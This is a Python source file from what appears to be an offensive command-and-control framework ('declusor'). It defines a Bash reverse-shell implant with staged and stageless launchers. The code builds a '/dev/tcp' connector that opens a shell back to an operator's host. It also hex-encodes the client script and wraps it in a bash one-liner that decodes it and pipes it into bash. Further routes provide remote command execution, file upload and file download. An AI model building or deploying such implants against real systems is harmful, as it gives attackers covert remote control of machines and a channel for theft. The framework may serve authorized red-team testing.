"""POSIX shell client implant extension, runtime adapter, and asset processor."""

from collections.abc import Mapping
from pathlib import Path
from types import MappingProxyType
from typing import Final

from declusor import config, contract, sdk, util

from .connection import ShellSocketConnection
from .renderer import ShellSocketRenderer

_DEFAULT_ROOT = Path(__file__).resolve().parent / "assets"
_CLIENT_FILENAME: Final[str] = "shell_socket_client.sh"
_STAGER_FILENAME: Final[str] = "shell_socket_stager.sh"
_CONNECTOR_PLACEHOLDER: Final[str] = ": # DECLUSOR_TRANSPORT_CONNECTOR"


class ShellSocketConfig(contract.ParsedArguments, total=False):
    """Client-specific configuration options for shell_socket."""


class ShellSocketImplant(contract.IImplantExtension[ShellSocketConfig]):
    """Implant that configures the POSIX/Bash reverse-shell client.

    Deploys a Bash payload that operates over bidirectional file descriptor 3,
    receiving its transport attachment snippet dynamically from the active
    ``ITransportRuntime`` (e.g. ``/dev/tcp`` for plain TCP).
    """

    name = "shell_socket"
    """Unique implant identifier."""

    description = "Bash-based reverse shell implant operating over FD 3."
    """Human-readable implant description."""

    version = "0.3.1"
    """SemVer version string."""

    author = "Declusor Team"
    """Author identifier."""

    target_runtime = config.TargetRuntime.BASH.value
    """Target runtime environment identifier for M x N transport composition."""

    options_type = ShellSocketConfig
    """Parsed options schema type."""

    routes = MappingProxyType(
        {
            config.OfficialRoute.LOAD.value: sdk.OFFICIAL_ROUTES[config.OfficialRoute.LOAD.value],
            config.OfficialRoute.COMMAND.value: sdk.OFFICIAL_ROUTES[config.OfficialRoute.COMMAND.value],
            config.OfficialRoute.SHELL.value: sdk.OFFICIAL_ROUTES[config.OfficialRoute.SHELL.value],
            config.OfficialRoute.UPLOAD.value: sdk.OFFICIAL_ROUTES[config.OfficialRoute.UPLOAD.value],
            config.OfficialRoute.DOWNLOAD.value: sdk.OFFICIAL_ROUTES[config.OfficialRoute.DOWNLOAD.value],
            config.OfficialRoute.EXECUTE.value: sdk.OFFICIAL_ROUTES[config.OfficialRoute.EXECUTE.value],
            config.OfficialRoute.INFO.value: sdk.OFFICIAL_ROUTES[config.OfficialRoute.INFO.value],
        }
    )
    """Immutable supported route table mappings."""

    supported_launcher_kinds: frozenset[config.LauncherKind] = frozenset(
        {
            config.LauncherKind.STAGED,
            config.LauncherKind.STAGELESS,
        }
    )
    """Set of supported launcher delivery kinds."""

    requires_binary_stream: bool = True
    """Protocol frames use raw NUL delimiters and require a binary-safe wire transport."""

    @classmethod
    def configure_parser(cls, parser: contract.IArgumentParser, /) -> None:
        """Register shell_socket-specific command-line arguments."""

        return None

    @classmethod
    def extract_options(cls, raw: Mapping[str, object], /) -> ShellSocketConfig:
        """Extract and construct typed options for shell_socket."""

        return ShellSocketConfig()

    @classmethod
    def build_config(
        cls,
        host: str,
        port: int,
        options: ShellSocketConfig,
        /,
        filesystem: contract.ImplantFilesystem | None = None,
        mode: config.ExecutionMode = config.DEFAULT_EXECUTION_MODE,
    ) -> contract.ImplantConfig[ShellSocketConfig]:
        """Build the shell_socket client configuration."""

        resolved_filesystem = filesystem or contract.ImplantFilesystem.from_root(_DEFAULT_ROOT)

        return contract.ImplantConfig(
            kind=cls.name,
            host=host,
            port=port,
            options=options,
            options_type=cls.options_type,
            filesystem=resolved_filesystem,
            mode=mode,
        )

    @classmethod
    def validate(cls, implant_config: contract.ImplantConfig[ShellSocketConfig], /) -> None:
        """Validate the shell_socket client configuration."""

        sdk.validate_implant_launchers(
            implant_config,
            client_filename=_CLIENT_FILENAME,
            stager_filename=_STAGER_FILENAME,
        )

    @classmethod
    def build_runtime(
        cls,
        implant_config: contract.ImplantConfig[ShellSocketConfig],
        /,
        *,
        client_connector: str = "",
    ) -> contract.IImplantRuntime:
        """Build the shell_socket runtime from implant configuration and transport connector."""

        return ShellSocketRuntime(implant_config, client_connector=client_connector)


class ShellSocketRuntime(contract.IImplantRuntime):
    """Runtime adapter between shell_socket configuration and accepted transports."""

    DEFAULT_WRAPPER_TEMPLATE: Final[str] = (
        """bash -c 'printf "%s" "$1" | while IFS= read -r -n2 byte; do printf "%b" "\\\\x$byte"; done | bash' _ '$DECLUSOR_SCRIPT'"""
    )
    """Default shell invocation template for monolithic stageless launcher."""

    STAGED_WRAPPER_TEMPLATE: Final[str] = "bash -c '$DECLUSOR_SCRIPT'"
    """Shell invocation template for lightweight staged loader."""

    def __init__(
        self,
        implant_config: contract.ImplantConfig[ShellSocketConfig],
        /,
        *,
        client_connector: str = "",
    ) -> None:
        """Initialize shell implant runtime with active configuration, renderer, and processor.

        Raises:
            TypeError: If ``implant_config`` is ``None``.
        """

        if implant_config is None:
            raise TypeError("ShellSocketRuntime: 'implant_config' cannot be None.")

        self._implant_config = implant_config
        self._client_connector = client_connector
        self._renderer = ShellSocketRenderer()
        self._processor = ShellSocketProcessor(implant_config.filesystem)

    @property
    def processor(self) -> contract.IImplantProcessor:
        """The shell_socket file store."""

        return self._processor

    @property
    def launcher(self) -> contract.LauncherDelivery:
        """Return the rendered shell client launcher delivery envelope."""

        kind = self._implant_config.launcher_kind
        rendered_bytes = self._processor.render_launcher(
            self._implant_config.host,
            self._implant_config.port,
            kind=kind,
            client_connector=self._client_connector,
        )

        wrapper = self.STAGED_WRAPPER_TEMPLATE if kind is config.LauncherKind.STAGED else self.DEFAULT_WRAPPER_TEMPLATE

        return contract.LauncherDelivery(
            script=rendered_bytes,
            wrapper_template=wrapper,
            kind=kind,
        )

    def bootstrap_stage1(self, raw_transport: contract.ITransport, /) -> None:
        """Transmit the null-terminated Stage-1 shell client (with connector) over the raw transport."""

        if self._implant_config.launcher_kind is not config.LauncherKind.STAGED:
            return

        stageless_bytes = self._processor.render_launcher(
            self._implant_config.host,
            self._implant_config.port,
            kind=config.LauncherKind.STAGELESS,
            client_connector=self._client_connector,
        )
        stage1_payload = util.decode_hex_bytes(stageless_bytes)
        util.validate_null_free(stage1_payload, label="Stage-1 shell payload")
        raw_transport.write(stage1_payload + b"\x00")

    def create_connection(self, transport: contract.ITransport, /) -> contract.IConnection:
        """Create a shell_socket connection for an accepted transport channel."""

        timeout = self._implant_config.timeout if self._implant_config.timeout is not None else config.DEFAULT_CONNECTION_TIMEOUT

        return ShellSocketConnection(
            transport,
            self._renderer,
            self._processor,
            timeout=timeout,
        )


class ShellSocketProcessor(sdk.AssetProcessor):
    """Filesystem adapter for shell implant templates, libraries and payloads."""

    def __init__(
        self,
        filesystem: contract.ImplantFilesystem,
        library_extensions: tuple[str, ...] = (".sh",),
        module_extensions: tuple[str, ...] = (".sh",),
    ) -> None:
        """Initialize asset processor with filesystem paths and permitted extensions."""

        super().__init__(
            filesystem,
            library_extensions=library_extensions,
            module_extensions=module_extensions,
            library_separator=b"\n",
        )

    def render_launcher(
        self,
        host: str,
        port: int,
        /,
        *,
        kind: config.LauncherKind = config.LauncherKind.STAGELESS,
        client_connector: str = "",
    ) -> bytes:
        """Read, interpolate, and render the client launcher script."""

        validated_host = util.validate_host(host, label="Host")
        validated_port = util.validate_port(port, label="Port")

        if kind is config.LauncherKind.STAGED:
            return self._render_staged_launcher(validated_host, validated_port)

        connector = client_connector.strip() if client_connector else f'exec 3<>"/dev/tcp/{validated_host}/{validated_port}" || exit 1'

        return self._render_stageless_launcher(validated_host, validated_port, connector=connector)

    def _render_staged_launcher(self, host: str, port: int) -> bytes:
        """Render the lightweight Stage-0 shell stager script."""

        stager_path = self._filesystem.launchers / _STAGER_FILENAME

        try:
            stager_template = self.load_launcher_text(_STAGER_FILENAME)
        except config.StorageValidationError as error:
            raise config.LauncherDeliveryError(f"Failed to read stager script: {error}", output_path=stager_path) from error

        rendered = util.format_template(
            stager_template,
            DECLUSOR_HOST=host,
            DECLUSOR_PORT=str(port),
        )

        return rendered.strip().encode("utf-8")

    def _render_stageless_launcher(self, host: str, port: int, *, connector: str) -> bytes:
        """Render and hex-encode the monolithic shell client script."""

        launcher_path = self._filesystem.launchers / _CLIENT_FILENAME

        try:
            client_script_template = self.load_launcher_text(_CLIENT_FILENAME)
        except config.StorageValidationError as error:
            raise config.LauncherDeliveryError(f"Failed to read client script: {error}", output_path=launcher_path) from error

        # Substitute launcher placeholders first so '$' tokens inside connector remain untouched.
        rendered = util.format_template(
            client_script_template,
            DECLUSOR_HOST=host,
            DECLUSOR_PORT=str(port),
        )
        with_connector = rendered.replace(_CONNECTOR_PLACEHOLDER, connector)

        return with_connector.strip().encode("utf-8").hex().encode("ascii")
